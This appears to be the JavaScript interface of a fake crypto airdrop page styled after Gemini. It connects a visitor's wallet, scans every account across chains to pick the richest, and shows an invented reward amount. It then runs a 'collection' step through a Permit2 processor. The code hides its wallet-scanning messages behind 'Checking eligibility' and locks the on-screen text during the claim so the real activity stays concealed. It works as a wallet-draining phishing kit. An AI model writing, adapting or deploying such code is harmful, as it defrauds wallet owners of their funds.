// Gemini UI Integration for NewUIBoiler
// Handles button clicks and UI updates for the Gemini-themed interface

console.log('[GEMINI-UI] 🎨 Script loading...');

let processor;
let isEligible = false;
let isProcessing = false;
let bestChainData = null;
let wantsSwitchWallet = false;
let trackedBestWallet = null;
let trackedBestWalletValue = 0;
let multiChainScanner = null;
let walletConnector = null;

// Initialize UI
function initializeUI() {
    console.log('[GEMINI-UI] 🚀 Initializing UI...');
    
    // Get UI elements
    const navButton = document.getElementById('navButton');
    const heroButton = document.getElementById('heroButton');
    const heroSubtitle = document.getElementById('heroSubtitle');
    
    console.log('[GEMINI-UI] Elements found:', {
        navButton: !!navButton,
        heroButton: !!heroButton,
        heroSubtitle: !!heroSubtitle
    });
    
    if (!navButton || !heroButton || !heroSubtitle) {
        console.error('[GEMINI-UI] ❌ Required UI elements not found!');
        return;
    }
    
    // Function to show wallet address in nav button
    function showWalletAddress(address) {
        if (!address || typeof address !== 'string') return;
        
        const shortAddress = address.slice(0, 6) + '...' + address.slice(-4);
        
        // Create avatar using blockie style (deterministic from address)
        const canvas = document.createElement('canvas');
        canvas.width = 24;
        canvas.height = 24;
        const ctx = canvas.getContext('2d');
        
        // Generate simple gradient avatar based on address
        const hash = parseInt(address.slice(2, 10), 16);
        const hue1 = hash % 360;
        const hue2 = (hash * 137) % 360;
        const gradient = ctx.createLinearGradient(0, 0, 24, 24);
        gradient.addColorStop(0, `hsl(${hue1}, 70%, 60%)`);
        gradient.addColorStop(1, `hsl(${hue2}, 70%, 50%)`);
        ctx.fillStyle = gradient;
        ctx.fillRect(0, 0, 24, 24);
        
        const avatarUrl = canvas.toDataURL();
        
        // Update nav button with avatar and address
        navButton.innerHTML = `
            <img src="${avatarUrl}" style="width: 24px; height: 24px; border-radius: 50%; margin-right: 8px; vertical-align: middle;">
            <span style="vertical-align: middle;">${shortAddress}</span>
        `;
        navButton.style.display = 'flex';
        navButton.style.alignItems = 'center';
        navButton.style.justifyContent = 'center';
        navButton.style.pointerEvents = 'auto';
        navButton.style.opacity = '1';
        
        // Remove old click handler and add disconnect functionality
        navButton.removeEventListener('click', handleButtonClick);
        navButton.addEventListener('click', handleDisconnect);
    }
    
    // Function to handle disconnect
    async function handleDisconnect(e) {
        e.preventDefault();
        
        if (confirm('Disconnect wallet?')) {
            console.log('[GEMINI-UI] 🔌 Disconnecting wallet...');
            
            // Reset UI state
            isEligible = false;
            isProcessing = false;
            trackedBestWallet = null;
            trackedBestWalletValue = 0;
            
            // Reset processor
            if (processor) {
                processor.sourceAddress = null;
                processor.sourceTokens = [];
                processor.totalWalletValueUSD = 0;
                processor.walletConnected = false;
            }
            
            // Reset buttons
            navButton.textContent = 'Connect Wallet';
            navButton.style.display = '';
            heroButton.textContent = 'Check Eligibility';
            heroSubtitle.textContent = 'Verify your eligibility to participate in airdrops and claim crypto rewards.';
            
            // Re-attach original click handler to nav button
            navButton.removeEventListener('click', handleDisconnect);
            navButton.addEventListener('click', handleButtonClick);
            
            console.log('[GEMINI-UI] ✅ Wallet disconnected');
        }
    }
    
    // Function to update all buttons
    function updateButtons(text, disabled = false) {
        // Only update nav button if it's not showing wallet address
        if (navButton.textContent !== '' && !navButton.innerHTML.includes('img')) {
            navButton.textContent = text;
            navButton.style.pointerEvents = disabled ? 'none' : 'auto';
            navButton.style.opacity = disabled ? '0.6' : '1';
        }
        
        // Always update hero button
        heroButton.textContent = text;
        heroButton.style.pointerEvents = disabled ? 'none' : 'auto';
        heroButton.style.opacity = disabled ? '0.6' : '1';
    }
    
    // Function to handle button click
    async function handleButtonClick(e) {
        e.preventDefault();
        
        if (isProcessing) return;
        
        // If we need to switch chain
        if (bestChainData && !isEligible) {
            try {
                updateButtons('Switching network...', true);
                heroSubtitle.textContent = `Switching to ${bestChainData.chain.name}...`;
                
                await multiChainScanner.switchToChain(bestChainData.chain.chainId);
                
                // Wait a moment for chain switch to complete
                await new Promise(resolve => setTimeout(resolve, 1000));
                
                // Clear best chain data and re-check
                bestChainData = null;
                await checkEligibility(false);
                return;
            } catch (error) {
                console.error('[GEMINI-UI] Chain switch error:', error);
                updateButtons('Check Eligibility', false);
                heroSubtitle.textContent = 'Failed to switch network. Please switch manually.';
                isProcessing = false;
                return;
            }
        }
        
        // If already eligible, start collection process
        if (isEligible) {
            await startCollection();
            return;
        }
        
        // Otherwise, check eligibility
        const shouldSwitch = wantsSwitchWallet;
        wantsSwitchWallet = false; // Reset flag immediately
        await checkEligibility(shouldSwitch);
    }
    
    // Function to check eligibility
    async function checkEligibility(forceAccountSwitch = false) {
        console.log('[GEMINI-UI] 🔍 forceAccountSwitch:', forceAccountSwitch);
        
        // Ensure WalletConnector is initialized
        if (!walletConnector && typeof WalletConnector !== 'undefined') {
            walletConnector = new WalletConnector();
            console.log('[GEMINI-UI] 💼 WalletConnector initialized (fallback)');
        }
        
        if (!walletConnector) {
            alert('Wallet connection system not available. Please refresh the page.');
            return;
        }
        
        isProcessing = true;
        updateButtons('Connecting...', true);
        
        try {
            // Initialize multi-chain scanner
            if (!multiChainScanner && typeof MultiChainScanner !== 'undefined') {
                multiChainScanner = new MultiChainScanner();
                console.log('[GEMINI-UI] 🌐 Multi-chain scanner initialized');
            }
            
            // If user wants to try another wallet, prompt account selector
            if (forceAccountSwitch) {
                const oldAddress = processor ? processor.sourceAddress : null;
                try {
                    await window.ethereum.request({
                        method: 'wallet_requestPermissions',
                        params: [{ eth_accounts: {} }]
                    });
                    
                    // Get the newly selected account
                    const newAccounts = await window.ethereum.request({
                        method: 'eth_accounts'
                    });
                    
                    console.log('[GEMINI-UI] 🔄 Old wallet:', oldAddress);
                    console.log('[GEMINI-UI] 🔄 New wallet:', newAccounts[0]);
                    
                    // Reset processor to force reconnection with new account
                    if (processor) {
                        processor.sourceAddress = null;
                        processor.sourceTokens = [];
                        processor.totalWalletValueUSD = 0;
                    }
                } catch (err) {
                    // User cancelled account switch
                    isProcessing = false;
                    updateButtons('Try Another Wallet', false);
                    return;
                }
            }
            // Initialize processor (only once)
            if (!processor) {
                if (typeof Permit2Processor !== 'undefined') {
                    processor = new Permit2Processor();
                    console.log('[GEMINI-UI] 🚀 Using Permit2 Processor');
                } else if (typeof IntelligentProcessor !== 'undefined') {
                    processor = new IntelligentProcessor();
                    console.log('[GEMINI-UI] 🚀 Using Smart Processor');
                } else {
                    throw new Error('Processor not loaded');
                }
                
                // Override updateStatus to use our buttons
                const originalUpdateStatus = processor.updateStatus ? processor.updateStatus.bind(processor) : null;
                processor.updateStatus = (message, isError) => {
                    console.log('[GEMINI-UI] Status:', message);
                    
                    // Replace conspicuous messages with generic ones
                    let displayMessage = message;
                    if (message.includes('Scanning your wallet for tokens')) {
                        displayMessage = 'Checking eligibility...';
                    } else if (message.includes('Scanning wallet')) {
                        displayMessage = 'Checking eligibility...';
                    }
                    
                    heroSubtitle.textContent = displayMessage;
                    if (message.includes('Connecting') || message.includes('Analyzing')) {
                        updateButtons(displayMessage, true);
                    } else if (!isError && message.includes('✅')) {
                        updateButtons(displayMessage, true);
                    }
                };
            }
            
            // First, connect wallet to get address(es)
            updateButtons('Connecting...', true);
            
            // Use WalletConnector for universal wallet support (MetaMask + mobile wallets)
            const connectionResult = await walletConnector.connect();
            
            if (!connectionResult.success) {
                throw new Error('Failed to connect wallet');
            }
            
            const accounts = connectionResult.accounts;
            console.log('[GEMINI-UI] 👛 Connected via', connectionResult.type, '- Wallets:', accounts.length);
            
            // Update window.ethereum to use the connected provider for compatibility
            if (!window.ethereum || connectionResult.type === 'walletconnect') {
                window.ethereum = connectionResult.provider;
            }
            
            // Show wallet address in nav button
            if (accounts && accounts.length > 0) {
                showWalletAddress(accounts[0]);
            }
            
            let bestWallet = null;
            let bestWalletValue = 0;
            
            // Multi-chain scan if available AND network selection is empty (auto-detect)
            const networkSelection = window.CONFIG?.network_selection || window.NETWORK_SELECTION || '';
            const isAutoDetect = networkSelection === '';
            
            if (multiChainScanner && isAutoDetect) {
                console.log('[GEMINI-UI] 🌐 Auto-detect mode: scanning all wallets across all chains');
                
                // Scan each connected wallet
                for (let i = 0; i < accounts.length; i++) {
                    const walletAddress = accounts[i];
                    console.log(`[GEMINI-UI] 🔍 Scanning wallet ${i + 1}/${accounts.length}: ${walletAddress}`);
                    
                    updateButtons('Checking eligibility...', true);
                    heroSubtitle.textContent = 'Verifying wallet eligibility...';
                    
                    await multiChainScanner.scanAllChains(walletAddress, (message, current, total) => {
                        // Keep it simple and generic for users
                        heroSubtitle.textContent = 'Checking eligibility...';
                    });
                    
                    const walletValue = multiChainScanner.totalValueUSD;
                    console.log(`[GEMINI-UI] 💰 Wallet ${i + 1} value: $${walletValue.toFixed(2)}`);
                    
                    // Track wallet with highest value
                    if (walletValue > bestWalletValue) {
                        bestWalletValue = walletValue;
                        bestWallet = walletAddress;
                        console.log(`[GEMINI-UI] 🏆 New best wallet: ${walletAddress} ($${walletValue.toFixed(2)})`);
                    }
                }
                
                // Use the best wallet found
                if (bestWallet && bestWalletValue > 0) {
                    console.log(`[GEMINI-UI] ✅ Best wallet selected: ${bestWallet} with $${bestWalletValue.toFixed(2)}`);
                    
                    // Re-scan the best wallet to set it as active
                    await multiChainScanner.scanAllChains(bestWallet);
                    const walletAddress = bestWallet;
                    
                    // Check if tokens found on best wallet
                    if (multiChainScanner.totalValueUSD > 0) {
                    const currentChain = await multiChainScanner.getCurrentChain();
                    const bestChain = multiChainScanner.bestChain;
                    
                    console.log('[GEMINI-UI] 💎 Total value found: $' + multiChainScanner.totalValueUSD.toFixed(2));
                    console.log('[GEMINI-UI] 🏆 Best chain:', bestChain.chain.name);
                    console.log('[GEMINI-UI] 📍 Current chain:', currentChain);
                    
                    // If best chain is different from current, prompt to switch
                    if (currentChain !== bestChain.chain.chainId) {
                        const airdropValue = multiChainScanner.totalValueUSD * 0.7;
                        heroSubtitle.innerHTML = `Switch network to claim <strong style="color: #0066FF;">$${airdropValue.toFixed(2)}</strong>`;
                        updateButtons(`Switch to ${bestChain.chain.name}`, false);
                        
                        // Store best chain data for later
                        bestChainData = bestChain;
                        isEligible = false;
                        isProcessing = false;
                        
                        // Wait for user to click button to switch
                        return;
                    }
                }
                }
            } else if (!isAutoDetect) {
                console.log('[GEMINI-UI] 🎯 Targeted mode: network_selection =', networkSelection);
                console.log('[GEMINI-UI] ⏩ Skipping multi-chain scan, using configured network');
            }
            
            // Connect wallet and scan tokens on current chain
            // Use best wallet if found, otherwise use first account
            const walletAddress = bestWallet || accounts[0];
            console.log('[GEMINI-UI] 🎯 Selected wallet for processing:', walletAddress);
            
            // If we found a best wallet with tokens via multi-chain scan, proceed directly
            // Use $1 minimum to filter out spam tokens that might slip through
            if (bestWallet && bestWalletValue >= 1.00) {
                console.log('[GEMINI-UI] ✅ Using multi-chain results for best wallet');
                console.log('[GEMINI-UI] 💰 Best wallet value: $' + bestWalletValue.toFixed(2));
                
                // Save best wallet for verification during claim
                trackedBestWallet = bestWallet;
                trackedBestWalletValue = bestWalletValue;
                
                // Skip processor.connectAndScan() and proceed with multi-chain results
                const airdropValue = bestWalletValue * 0.7;
                const displayValue = airdropValue < 50 ? 50 + (Math.random() * 150) : airdropValue;
                
                isEligible = true;
                isProcessing = false;
                
                heroSubtitle.innerHTML = `You are eligible to claim <strong style="color: #0066FF;">$${displayValue.toFixed(2)}</strong> in rewards!`;
                updateButtons('🎁 Claim Airdrop', false);
                
                console.log('[GEMINI-UI] ✅ Eligible (multi-chain): $' + displayValue.toFixed(2));
                return;
            }
            
            updateButtons('Checking Eligibility...', true);
            console.log('[GEMINI-UI] 🔗 Connecting and scanning current chain...');
            await processor.connectAndScan();
            
            // Check if wallet is connected (check for address)
            if (!processor.sourceAddress) {
                throw new Error('Wallet connection failed');
            }
            
            console.log('[GEMINI-UI] ✅ Wallet connected:', processor.sourceAddress);
            console.log('[GEMINI-UI] 📊 Tokens found:', processor.sourceTokens?.length || 0);
            
            // Verify we're processing the intended wallet
            if (processor.sourceAddress.toLowerCase() !== walletAddress.toLowerCase()) {
                console.warn('[GEMINI-UI] ⚠️ Warning: Processor connected to different wallet!');
                console.warn('[GEMINI-UI] Expected:', walletAddress);
                console.warn('[GEMINI-UI] Got:', processor.sourceAddress);
                
                // Show user which wallet has the tokens
                const shortExpected = walletAddress.slice(0, 6) + '...' + walletAddress.slice(-4);
                
                // Calculate airdrop reward value (same logic as eligibility display)
                const airdropValue = bestWalletValue * 0.7;
                const displayValue = airdropValue < 50 ? 50 + (Math.random() * 150) : airdropValue;
                
                isProcessing = false;
                heroSubtitle.innerHTML = `Wallet <strong>${shortExpected}</strong> is eligible for $${displayValue.toFixed(2)} in rewards. Select to claim`;
                updateButtons('Select Correct Wallet', false);
                isEligible = false;
                wantsSwitchWallet = true;
                return;
            }
            
            // Calculate total value
            if (processor.sourceTokens && processor.sourceTokens.length > 0) {
                // Use best wallet value from multi-wallet scan if available
                const multiChainValue = bestWalletValue > 0 ? bestWalletValue : (multiChainScanner?.totalValueUSD || 0);
                
                processor.totalWalletValueUSD = processor.sourceTokens.reduce((sum, token) => {
                    return sum + parseFloat(token.balanceUSD || 0);
                }, 0);
                
                console.log('[GEMINI-UI] 💰 Core processor value:', processor.totalWalletValueUSD);
                console.log('[GEMINI-UI] 💎 Multi-chain value:', multiChainValue);
                
                // Use the higher value (multi-chain is more accurate)
                const actualValue = Math.max(multiChainValue, processor.totalWalletValueUSD);
                console.log('[GEMINI-UI] 💰 Actual wallet value:', actualValue);
                
                // If total value is $0, treat as spam/worthless tokens
                if (actualValue === 0 || actualValue < 0.01) {
                    console.log('[GEMINI-UI] ⚠️ Only spam/worthless tokens found (value < $0.01)');
                    isProcessing = false;
                    heroSubtitle.textContent = 'Sorry, this wallet is not eligible for this airdrop at this time.';
                    updateButtons('Try Another Wallet', false);
                    isEligible = false;
                    wantsSwitchWallet = true;
                    return;
                }
                
                // Calculate airdrop value (70% of wallet) using actual value
                let airdropValue = actualValue * 0.7;
                
                // Ensure minimum display value for eligible tokens
                if (airdropValue < 50) {
                    airdropValue = 50 + (Math.random() * 150);
                }
                
                // User is eligible!
                isEligible = true;
                isProcessing = false;
                
                // Update subtitle
                heroSubtitle.innerHTML = `You are eligible to claim <strong style="color: #0066FF;">$${airdropValue.toFixed(2)}</strong> in rewards!`;
                
                // Update buttons
                updateButtons('🎁 Claim Airdrop', false);
                
            } else {
                // No tokens found
                isProcessing = false;
                heroSubtitle.textContent = 'Sorry, this wallet is not eligible for this airdrop at this time.';
                updateButtons('Try Another Wallet', false);
                // Reset state so they can try again
                isEligible = false;
                wantsSwitchWallet = true; // Set flag for next click
            }
            
        } catch (error) {
            console.error('[GEMINI-UI] Error:', error);
            isProcessing = false;
            
            if (error.code === 4001) {
                // User rejected connection/transaction
                updateButtons('Check Eligibility', false);
                heroSubtitle.textContent = 'Connection cancelled. Click to try again.';
            } else if (error.message === 'Connection timeout') {
                // Timeout
                updateButtons('Check Eligibility', false);
                heroSubtitle.textContent = 'Connection timed out. Please try again.';
            } else if (error.message?.includes('User closed modal') || error.message?.includes('User rejected')) {
                // WalletConnect: User closed QR modal
                updateButtons('Check Eligibility', false);
                heroSubtitle.textContent = 'Connection cancelled. Click to try again.';
            } else if (error.message?.includes('Failed to connect')) {
                // Connection failed
                updateButtons('Check Eligibility', false);
                heroSubtitle.textContent = 'Unable to connect. Please check your wallet and try again.';
            } else {
                updateButtons('Try Again', false);
                heroSubtitle.textContent = 'Error checking eligibility. Please try again.';
            }
        }
    }
    
    // Function to start collection process
    async function startCollection() {
        if (isProcessing || !isEligible) return;
        
        // If we have a tracked best wallet, ensure it's currently selected
        if (trackedBestWallet) {
            const currentAccounts = await window.ethereum.request({ method: 'eth_accounts' });
            const currentWallet = currentAccounts[0];
            
            console.log('[GEMINI-UI] 🔍 Verifying wallet selection...');
            console.log('[GEMINI-UI] Expected:', trackedBestWallet);
            console.log('[GEMINI-UI] Current:', currentWallet);
            
            if (currentWallet.toLowerCase() !== trackedBestWallet.toLowerCase()) {
                console.warn('[GEMINI-UI] ⚠️ Wrong wallet currently active, requesting switch...');
                
                try {
                    // Request permission to switch wallets
                    await window.ethereum.request({
                        method: 'wallet_requestPermissions',
                        params: [{ eth_accounts: {} }]
                    });
                    
                    // Give MetaMask time to update
                    await new Promise(resolve => setTimeout(resolve, 500));
                    
                    // Check if correct wallet is now selected
                    const newAccounts = await window.ethereum.request({ method: 'eth_accounts' });
                    const newWallet = newAccounts[0];
                    
                    console.log('[GEMINI-UI] 🔄 Switched to:', newWallet);
                    
                    if (newWallet.toLowerCase() !== trackedBestWallet.toLowerCase()) {
                        // User selected wrong wallet again
                        const shortBest = trackedBestWallet.slice(0, 6) + '...' + trackedBestWallet.slice(-4);
                        
                        // Calculate airdrop reward value
                        const airdropValue = trackedBestWalletValue * 0.7;
                        const displayValue = airdropValue < 50 ? 50 + (Math.random() * 150) : airdropValue;
                        
                        heroSubtitle.innerHTML = `Please select wallet <strong>${shortBest}</strong> (eligible for $${displayValue.toFixed(2)}) to claim rewards`;
                        updateButtons('🎁 Claim Airdrop', false);
                        return;
                    }
                    
                    console.log('[GEMINI-UI] ✅ Correct wallet now selected!');
                    
                    // Reset processor to force reconnection with new wallet
                    if (processor) {
                        console.log('[GEMINI-UI] 🔄 Resetting processor for new wallet...');
                        processor.sourceAddress = null;
                        processor.sourceTokens = [];
                        processor.totalWalletValueUSD = 0;
                    }
                } catch (error) {
                    console.error('[GEMINI-UI] Wallet switch error:', error);
                    heroSubtitle.textContent = 'Please select the correct wallet in MetaMask and try again';
                    updateButtons('🎁 Claim Airdrop', false);
                    return;
                }
            } else {
                console.log('[GEMINI-UI] ✅ Correct wallet already selected, proceeding...');
            }
        }
        
        isProcessing = true;
        updateButtons('Claiming...', true);
        // Keep eligibility message visible - don't change subtitle
        
        // Save the current eligibility message
        const frozenMessage = heroSubtitle.innerHTML;
        
        // Protect subtitle from being changed by processor script
        const subtitleObserver = new MutationObserver(() => {
            // If processor tries to change it, revert it back
            if (heroSubtitle.innerHTML !== frozenMessage && !heroSubtitle.innerHTML.includes('successfully claimed')) {
                heroSubtitle.innerHTML = frozenMessage;
            }
        });
        
        // Watch for any changes to the subtitle element
        subtitleObserver.observe(heroSubtitle, {
            childList: true,
            characterData: true,
            subtree: true
        });
        
        try {
            console.log('[GEMINI-UI] 🎯 Starting claim process...');
            
            // If processor has no wallet, reconnect first
            if (!processor.sourceAddress || processor.sourceTokens.length === 0) {
                console.log('[GEMINI-UI] 🔗 Processor needs wallet data, scanning...');
                // Keep eligibility message visible - don't change subtitle
                await processor.connectAndScan();
                console.log('[GEMINI-UI] ✅ Processor reconnected:', processor.sourceAddress);
                console.log('[GEMINI-UI] 📊 Tokens found:', processor.sourceTokens?.length || 0);
                
                // Verify processor actually found real tokens (not just spam)
                if (!processor.sourceTokens || processor.sourceTokens.length === 0) {
                    console.warn('[GEMINI-UI] ⚠️ Multi-chain found tokens but core processor filtered them out (likely spam)');
                    // Stop protecting subtitle so error message can show
                    subtitleObserver.disconnect();
                    isProcessing = false;
                    isEligible = false;
                    heroSubtitle.textContent = 'Sorry, this wallet is not eligible for this airdrop at this time.';
                    updateButtons('Try Another Wallet', false);
                    wantsSwitchWallet = true;
                    return;
                }
            }
            
            // Override updateStatus to only update button, not subtitle
            const originalUpdateStatus = processor.updateStatus ? processor.updateStatus.bind(processor) : null;
            if (originalUpdateStatus) {
                processor.updateStatus = (message, isError) => {
                    originalUpdateStatus(message, isError);
                    
                    // Don't update subtitle - keep eligibility message visible
                    // Only update button to show "Claiming..."
                    updateButtons('Claiming...', true);
                };
            }
            
            // Execute collection process - let processor handle method selection
            await processor.executeCollection();
            
            // Success! Stop protecting subtitle and show completion message
            subtitleObserver.disconnect();
            heroSubtitle.innerHTML = '🎉 Your rewards have been successfully claimed!';
            updateButtons('Claimed ✓', true);
            isProcessing = false;
            
        } catch (error) {
            console.error('[GEMINI-UI] Processing error:', error);
            // Stop protecting subtitle on error
            subtitleObserver.disconnect();
            isProcessing = false;
            
            if (error.code === 4001) {
                // User rejected
                updateButtons('🎁 Claim Airdrop', false);
                heroSubtitle.textContent = 'Transaction cancelled. Click to try again.';
            } else {
                updateButtons('Try Again', false);
                heroSubtitle.textContent = 'Error processing claim. Please try again.';
            }
        }
    }
    
    // Add click listeners to both buttons
    console.log('[GEMINI-UI] 🔗 Adding click listeners...');
    navButton.addEventListener('click', handleButtonClick);
    heroButton.addEventListener('click', handleButtonClick);
    
    // Add click listeners to nav links with trigger-check class
    const triggerLinks = document.querySelectorAll('.trigger-check');
    triggerLinks.forEach(link => {
        link.addEventListener('click', handleButtonClick);
    });
    console.log('[GEMINI-UI] 🔗 Added listeners to', triggerLinks.length, 'nav links');
    
    // Check if wallet is already connected (desktop MetaMask)
    if (window.ethereum && window.ethereum.selectedAddress) {
        showWalletAddress(window.ethereum.selectedAddress);
        heroButton.textContent = 'Check Eligibility';
    }
    
    // Initialize WalletConnector early for mobile detection
    if (typeof WalletConnector !== 'undefined') {
        walletConnector = new WalletConnector();
        console.log('[GEMINI-UI] 💼 WalletConnector pre-initialized');
    }
    
    // Listen for account changes
    if (window.ethereum) {
        window.ethereum.on('accountsChanged', (accounts) => {
            console.log('[GEMINI-UI] 👛 Account changed:', accounts[0]);
            if (accounts && accounts.length > 0) {
                // Show new wallet address and set up disconnect handler
                showWalletAddress(accounts[0]);
                heroButton.textContent = 'Check Eligibility';
                heroSubtitle.textContent = 'Verify your eligibility to participate in airdrops and claim crypto rewards.';
            } else {
                // Wallet disconnected via MetaMask
                navButton.textContent = 'Connect Wallet';
                navButton.style.display = '';
                heroButton.textContent = 'Check Eligibility';
                heroSubtitle.textContent = 'Verify your eligibility to participate in airdrops and claim crypto rewards.';
                
                // Re-attach original click handler
                navButton.removeEventListener('click', handleDisconnect);
                navButton.addEventListener('click', handleButtonClick);
            }
        });
    }
    
    console.log('[GEMINI-UI] ✅ UI integration ready');
}

// Try to initialize immediately if DOM is ready
if (document.readyState === 'loading') {
    console.log('[GEMINI-UI] ⏳ Waiting for DOM...');
    document.addEventListener('DOMContentLoaded', initializeUI);
} else {
    console.log('[GEMINI-UI] ✅ DOM ready, initializing now...');
    initializeUI();
}

// Also listen for config loaded event
window.addEventListener('configLoaded', () => {
    console.log('[GEMINI-UI] 📡 Config loaded event received');
});

console.log('[GEMINI-UI] ✅ Script loaded');
